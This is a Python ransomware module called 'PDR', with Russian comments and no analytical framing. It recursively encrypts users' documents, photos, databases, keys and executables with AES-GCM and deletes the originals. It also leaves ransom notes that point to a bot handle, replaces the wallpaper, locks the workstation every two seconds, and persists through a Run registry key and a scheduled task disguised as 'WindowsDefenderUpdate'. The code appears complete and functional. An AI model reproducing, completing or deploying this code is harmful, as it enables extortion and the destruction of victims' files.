import os
import sys
import ctypes
import winreg
import threading
import subprocess
import time
from pathlib import Path
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Protocol.KDF import PBKDF2

EXT = ".pdr"
NOTE = "READ_ME_PDR.txt"
DESKTOP_WALL = "pdr_wallpaper.bmp"

# ---------- лимиты ----------
MAX_FILE_SIZE = 1024 * 1024 * 1024   # 1 GB
MIN_FILE_SIZE = 64                    # мелочь не трогаем

# ---------- целевые папки ----------
def _user_dirs() -> list[Path]:
    out = []
    home = Path.home()
    for name in ("Desktop", "Documents", "Downloads", "Pictures",
                 "Music", "Videos", "OneDrive", "Favorites", "Contacts"):
        p = home / name
        if p.exists():
            out.append(p)
    # AppData для профилей браузеров/мессенджеров
    for env in ("APPDATA", "LOCALAPPDATA"):
        b = os.getenv(env)
        if b:
            out.append(Path(b))
    return out

# ---------- расширения ----------
TARGET_EXTS = {
    # документы
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt",
    ".rtf", ".odt", ".ods", ".odp", ".csv", ".epub",
    # медиа
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".raw", ".heic",
    ".mp3", ".wav", ".flac", ".aac", ".ogg",
    ".mp4", ".avi", ".mkv", ".mov", ".wmv", ".flv",
    # архивы
    ".zip", ".rar", ".7z", ".tar", ".gz", ".bz2", ".xz",
    # базы
    ".db", ".sqlite", ".sql", ".mdb", ".accdb",
    # код / конфиги
    ".py", ".js", ".ts", ".java", ".cs", ".cpp", ".h", ".hpp", ".php",
    ".rb", ".go", ".rs", ".swift", ".kt", ".json", ".yaml", ".yml",
    ".xml", ".ini", ".cfg", ".toml", ".env",
    # ключи
    ".key", ".pem", ".crt", ".pfx", ".p12", ".asc", ".gpg",
    # дизайн
    ".psd", ".ai", ".svg", ".fig", ".xd", ".sketch",
    # exe / dll / msi (в пользовательских папках)
    ".exe", ".dll", ".msi", ".bat", ".cmd", ".ps1", ".vbs",
}

# ---------- исключения ----------
_EXCLUDE_NAMES = {
    "pdr.exe", "winlogon.exe", "explorer.exe",
    "ntdll.dll", "kernel32.dll", "user32.dll", "advapi32.dll",
}

_EXCLUDE_DIRS = {
    "windows", "winsxs", "system32", "syswow64",
    "program files", "program files (x86)", "programdata",
    "microsoft", "windows defender",
}

def _is_excluded(path: Path) -> bool:
    if path.name.lower() in _EXCLUDE_NAMES:
        return True
    parts = {p.lower() for p in path.parts}
    if parts & _EXCLUDE_DIRS:
        return True
    return False

def _derive(key: bytes, salt: bytes) -> bytes:
    return PBKDF2(key, salt, dkLen=32, count=100_000)

# ---------- шифрование ----------
def _encrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() == EXT:
            return False
        if path.suffix.lower() not in TARGET_EXTS:
            return False
        if _is_excluded(path):
            return False
        try:
            st = path.stat()
        except OSError:
            return False
        if st.st_size < MIN_FILE_SIZE or st.st_size > MAX_FILE_SIZE:
            return False

        plaintext = path.read_bytes()
        salt = get_random_bytes(16)
        key = _derive(master, salt)
        nonce = get_random_bytes(12)
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        ct, tag = cipher.encrypt_and_digest(plaintext)

        blob = b"PDR1" + salt + nonce + tag + ct
        enc_path = path.with_suffix(path.suffix + EXT)
        enc_path.write_bytes(blob)
        path.unlink()
        return True
    except (PermissionError, OSError, MemoryError):
        return False
    except Exception:
        return False

# ---------- расшифровка ----------
def _decrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() != EXT:
            return False
        blob = path.read_bytes()
        if blob[:4] != b"PDR1":
            return False
        salt, nonce, tag, ct = blob[4:20], blob[20:32], blob[32:48], blob[48:]
        key = _derive(master, salt)
        plain = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
        orig = path.with_suffix("")
        orig.write_bytes(plain)
        path.unlink()
        return True
    except Exception:
        return False

# ---------- wallpaper ----------
def _wallpaper():
    try:
        w, h = 1920, 1080
        row = b"\x00" * (w * 3)
        pad = (4 - (w * 3) % 4) % 4
        pixels = (row + b"\x00" * pad) * h
        header = b"BM" + (54 + len(pixels)).to_bytes(4, "little") + b"\x00" * 4
        header += (54).to_bytes(4, "little")
        header += (40).to_bytes(4, "little")
        header += w.to_bytes(4, "little", signed=True)
        header += h.to_bytes(4, "little", signed=True)
        header += (1).to_bytes(2, "little")
        header += (24).to_bytes(2, "little")
        header += b"\x00" * 24
        bmp = header + pixels
        out = Path(os.getenv("TEMP", "C:\\")) / DESKTOP_WALL
        out.write_bytes(bmp)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, str(out), 3)
    except Exception:
        pass

# ---------- lock ----------
def _lock_screen_block():
    def _loop():
        while True:
            try:
                ctypes.windll.user32.LockWorkStation()
            except Exception:
                pass
            time.sleep(2)
    threading.Thread(target=_loop, daemon=True).start()

def _note(path: Path, hwid: str, bot: str, password: str):
    text = (
        "=========================================\n"
        "  YOUR FILES ARE ENCRYPTED — PDR\n"
        "=========================================\n\n"
        f"HWID: {hwid}\n\n"
        "All your documents, photos and databases\n"
        "have been encrypted with AES-256-GCM.\n\n"
        "TO DECRYPT:\n"
        "1. Download wirisMD\n"
        f"2. Open it, enter password: {password}\n"
        "3. Select the folder, click Decrypt\n\n"
        f"Bot: @{bot}\n\n"
        "Do not modify .pdr files — that will\n"
        "destroy your chance of recovery.\n"
    )
    (path / NOTE).write_text(text, encoding="utf-8")

# ---------- persistence ----------
def _persist(script_path: Path):
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                            r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, "WindowsDefenderUpdate", 0, winreg.REG_SZ, str(script_path))
    except Exception:
        pass
    try:
        task = f'schtasks /Create /TN "WindowsDefenderUpdate" /TR "\"{script_path}\"" /SC ONLOGON /RL HIGHEST /F'
        subprocess.run(task, shell=True, capture_output=True)
    except Exception:
        pass

def _self_script() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

# ---------- RUN ----------
def run(master_key: bytes, hwid: str, bot_username: str, work_dir: Path,
        password: str = "") -> dict:
    stats = {"encrypted": 0, "notes": 0, "errors": 0}
    for root in _user_dirs():
        if not root.exists():
            continue
        try:
            for path in root.rglob("*"):
                if not path.is_file():
                    continue
                if _encrypt_file(path, master_key):
                    stats["encrypted"] += 1
        except Exception:
            stats["errors"] += 1
        try:
            _note(root, hwid, bot_username, password)
            stats["notes"] += 1
        except Exception:
            pass
    _persist(_self_script())
    _wallpaper()
    _lock_screen_block()
    return stats

# ---------- decrypt all ----------
def decrypt_all(master_key: bytes) -> int:
    count = 0
    for root in _user_dirs():
        if not root.exists():
            continue
        for path in root.rglob(f"*{EXT}"):
            if _decrypt_file(path, master_key):
                count += 1
    return count
